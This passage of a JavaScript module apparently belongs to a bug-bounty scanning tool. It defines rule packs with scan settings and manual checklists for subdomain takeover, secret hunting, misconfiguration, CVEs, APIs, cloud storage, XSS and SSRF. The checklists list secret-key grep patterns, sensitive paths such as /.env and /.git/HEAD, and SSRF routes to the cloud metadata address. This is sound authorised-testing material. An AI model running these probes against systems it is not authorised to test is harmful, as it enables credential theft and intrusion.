    tags: 'cve,exposure,misconfig,default-login,takeover,tech,cms,panel',
    excludeTags: 'intrusive,dos',
    scan: { maxEndpoints: 100, timeoutMinutes: 45, depth: 2, rateLimit: 150 },
    skip: [],
    manual: [
      'Fingerprint every host before trusting a template hit — version banners lie',
      'Confirm a CVE with a version check plus the vendor advisory, not the template name',
      'Re-run any hit from a different source IP to rule out a WAF custom page',
    ],
  },
  {
    id: 'deep',
    label: 'Deep sweep',
    intent: 'Long engagement, medium included, more endpoints — schedule it and walk away.',
    severity: 'critical,high,medium',
    tags: 'cve,exposure,misconfig,default-login,takeover,tech,cms,panel,wordpress,joomla,drupal',
    excludeTags: 'intrusive,dos',
    scan: { maxEndpoints: 150, timeoutMinutes: 60, depth: 3, rateLimit: 120 },
    skip: [],
    manual: [
      'Budget in requests, not minutes: templates × endpoints × 2.5 at the observed rps',
      'Stop the scan if the WAF error ratio passes ~10% — the results are noise at that point',
    ],
  },
  {
    id: 'takeover',
    label: 'Subdomain takeover',
    intent: 'Dangling CNAMEs and unclaimed buckets/services across the whole subdomain list.',
    severity: 'high,critical',
    tags: 'takeover,dns,cloud',
    excludeTags: 'intrusive,dos',
    scan: { maxEndpoints: 60, timeoutMinutes: 25, depth: 1, rateLimit: 100 },
    skip: ['katana'],
    manual: [
      'Resolve every host; a CNAME to an unclaimed S3/Heroku/GitHub Pages target is the finding',
      'Confirm by claiming the resource on a throwaway account — never leave it claimed',
      'Check NS delegation too: a dangling NS is a full-domain takeover',
      'Report with the exact CNAME chain and a screenshot of the unclaimed provider page',
    ],
  },
  {
    id: 'secrets',
    label: 'Secrets & JS analysis',
    intent: 'Find keys in bundles, source maps and public repos before someone else does.',
    severity: 'high,critical,medium',
    tags: 'exposure,js,config,backup,debug',
    excludeTags: 'intrusive,dos',
    scan: { maxEndpoints: 120, timeoutMinutes: 30, depth: 3, rateLimit: 120 },
    skip: [],
    manual: [
      'Pull every .js and .map file; grep for aws_, AIza, sk_live, xox[baprs]-, gh[pous]_',
      'Check source maps for original paths — they name internal services',
      'Verify a key with a read-only call before reporting; a dead key is not a finding',
      'Check the same key against GitHub search — it may already be public and out of scope',
    ],
  },
  {
    id: 'misconfig',
    label: 'Misconfiguration & exposure',
    intent: 'Debug endpoints, directory listing, backup files, exposed panels, default creds.',
    severity: 'high,medium,critical',
    tags: 'exposure,misconfig,debug,backup,config,panel,default-login',
    excludeTags: 'intrusive,dos',
    scan: { maxEndpoints: 100, timeoutMinutes: 30, depth: 2, rateLimit: 150 },
    skip: [],
    manual: [
      'Try the boring paths: /.git/HEAD, /.env, /backup.zip, /server-status, /actuator/env',
      'A default login is only a finding if you can change state with it — prove one write',
      'Check for directory listing on upload and asset directories',
      'Verify .git exposure with a real object read, not just a 200 on /.git/',
    ],
  },
  {
    id: 'cves',
    label: 'Known CVE sweep',
    intent: 'Version-matched CVEs on whatever the fingerprint says is running.',
    severity: 'critical,high',
    tags: 'cve',
    excludeTags: 'intrusive,dos',
    scan: { maxEndpoints: 80, timeoutMinutes: 40, depth: 2, rateLimit: 150 },
    skip: [],
    manual: [
      'Banner → exact version → vendor advisory → exploitability. Skip any step and you file a false positive',
      'A patched-looking version can still be vulnerable behind a backport; check the changelog',
      'Do not run destructive PoCs on production — prove with a read-only request or a timing oracle',
    ],
  },
  {
    id: 'api',
    label: 'API surface',
    intent: 'GraphQL, OpenAPI docs, version drift and broken object-level authorisation.',
    severity: 'high,critical,medium',
    tags: 'api,graphql,swagger,exposure,misconfig',
    excludeTags: 'intrusive,dos',
    scan: { maxEndpoints: 120, timeoutMinutes: 35, depth: 3, rateLimit: 120 },
    skip: [],
    manual: [
      'Hunt for /swagger.json, /openapi.json, /v3/api-docs, /graphql — schema first, fuzz later',
      'Create two accounts and swap object ids: IDOR is still the highest-yield bug class',
      'Test old API versions: /v1 where the UI uses /v2',
      'Check whether the gateway enforces auth that the service itself does not',
    ],
  },
  {
    id: 'cloud',
    label: 'Cloud & storage',
    intent: 'S3/GCS/Azure blobs, metadata reachability, and public buckets named after the target.',
    severity: 'critical,high',
    tags: 'cloud,s3,azure,gcp,exposure,misconfig',
    excludeTags: 'intrusive,dos',
    scan: { maxEndpoints: 60, timeoutMinutes: 25, depth: 1, rateLimit: 100 },
    skip: ['katana'],
    manual: [
      'Enumerate bucket names from JS, DNS and certificate SANs, then test list permission only',
      'A public bucket is a finding only if it holds data the program considers sensitive',
      'Check for SSRF-reachable metadata endpoints on every URL-fetching feature',
      'Redact any credential you recover before it touches a report or a screenshot',
    ],
  },
  {
    id: 'xss',
    label: 'XSS & client-side',
    intent: 'Reflection hunting with the payload forge open in the next tab.',
    severity: 'high,medium',
    tags: 'xss,dom,injection',
    excludeTags: 'intrusive,dos,fuzz',
    scan: { maxEndpoints: 150, timeoutMinutes: 30, depth: 3, rateLimit: 120 },
    skip: [],
    manual: [
      'Find the sink before the payload: innerHTML, document.write, eval, href assignment',
      'Check the CSP — a missing script-src makes reflected XSS trivially exploitable',
      'Test stored paths: profile names, comments, file names, support tickets',
      'A self-XSS that needs the victim to paste code is not a valid report on most programs',
    ],
  },
  {
    id: 'ssrf',
    label: 'SSRF & fetch features',
    intent: 'Every feature that takes a URL, aimed at your own listener first.',
    severity: 'high,critical',
    tags: 'ssrf,oast,exposure',
    excludeTags: 'intrusive,dos',
    scan: { maxEndpoints: 100, timeoutMinutes: 30, depth: 2, rateLimit: 100 },
    skip: [],
    manual: [
      'Start with a collaborator URL — a callback proves the server fetched it',
      'Then test loopback, then metadata, then scheme smuggling, in that order',
      'Check redirect-following: an allowed host that 302s to 169.254.169.254 is the bug',
      'DNS rebinding beats an allow-list that resolves once at validation time',
    ],
  },
];

function packs() {
  return RULE_PACKS.map((p) => ({ ...p, manualCount: p.manual.length }));
}

function packById(id) {
  return RULE_PACKS.find((p) => p.id === String(id || '').toLowerCase()) || null;
}

/** Translate a pack into the option object POST /api/scan/start accepts. */
function packToScanOptions(id) {
  const pack = packById(id);
  if (!pack) {
    const err = new Error(`unknown rule pack: ${id}`);
    err.code = 'UNKNOWN_PACK';
    throw err;
  }
  return {
    pack: pack.id,
    severity: pack.severity,
    includeTags: pack.tags,
    excludeTags: pack.excludeTags,
    maxEndpoints: pack.scan.maxEndpoints,
    timeoutMinutes: pack.scan.timeoutMinutes,
    katanaDepth: pack.scan.depth,
    rateLimit: pack.scan.rateLimit,
    skipStages: pack.skip,
    manual: pack.manual,
  };
}

/**
 * Merge several packs into one option set (the checklist in the Agent page).
 *
 * The rules are deliberately conservative:
 *   severity / tags   union      - never lose a detection the operator ticked
 *   budget            max        - the widest single requirement wins
 *   rateLimit         min        - the slowest pack sets the pace
 *   skipStages        intersection - a stage is only skipped if every pack skips it
 *   manual            union      - deduplicated checklist
 */
function mergePacks(ids) {
  const list = [...new Set((Array.isArray(ids) ? ids : []).map((id) => String(id || '').toLowerCase()))].filter(Boolean);
  if (!list.length) {
    const err = new Error('no packs selected');
    err.code = 'EMPTY_SELECTION';
    throw err;
  }
  const chosen = list.map((id) => {
    const pack = packById(id);
    if (!pack) {
      const err = new Error(`unknown rule pack: ${id}`);
      err.code = 'UNKNOWN_PACK';
      throw err;
    }
    return pack;
  });

  const severities = [];
  const include = [];
  const exclude = [];
  const manual = [];
  const seenRule = new Set();

  for (const pack of chosen) {
    for (const s of pack.severity.split(',')) {
      const value = s.trim().toLowerCase();
      if (value && !severities.includes(value)) severities.push(value);
    }
    for (const tag of pack.tags.split(',')) {
      const value = tag.trim();
      if (value && !include.includes(value)) include.push(value);
    }
    for (const tag of pack.excludeTags.split(',')) {
      const value = tag.trim();
      if (value && !exclude.includes(value)) exclude.push(value);
    }
    for (const rule of pack.manual) {
      if (seenRule.has(rule)) continue;
      seenRule.add(rule);
      manual.push(rule);
    }
  }

  const skip = chosen
    .map((pack) => new Set(pack.skip))
    .reduce((acc, set) => acc.filter((stage) => set.has(stage)), [...new Set(chosen[0].skip)]);

  /* The scan validator caps each tag string at 200 characters; a wide
     selection would otherwise be rejected at start time. Drop whole tags. */
  const capTags = (list) => {
    const kept = [...list];
    while (kept.length && kept.join(',').length > 200) kept.pop();
    return kept.join(',');
  };

  return {
    packs: chosen.map((p) => p.id),
    options: {
      severity: severities.join(','),
      includeTags: capTags(include),
      excludeTags: capTags(exclude),
      maxEndpoints: Math.max(...chosen.map((p) => p.scan.maxEndpoints)),
      timeoutMinutes: Math.max(...chosen.map((p) => p.scan.timeoutMinutes)),
      katanaDepth: Math.max(...chosen.map((p) => p.scan.depth)),
      rateLimit: Math.min(...chosen.map((p) => p.scan.rateLimit)),
      skipStages: skip,
    },
    manual,
  };
}

module.exports = {
  families,
  familyById,
  search,
  synthesize,
  packs,
  packById,
  packToScanOptions,
  mergePacks,
  counts: () => ({
    families: FAMILIES.length,
    payloads: PAYLOADS.length,
    packs: RULE_PACKS.length,
    rules: RULE_PACKS.reduce((n, p) => n + p.manual.length, 0),
  }),
};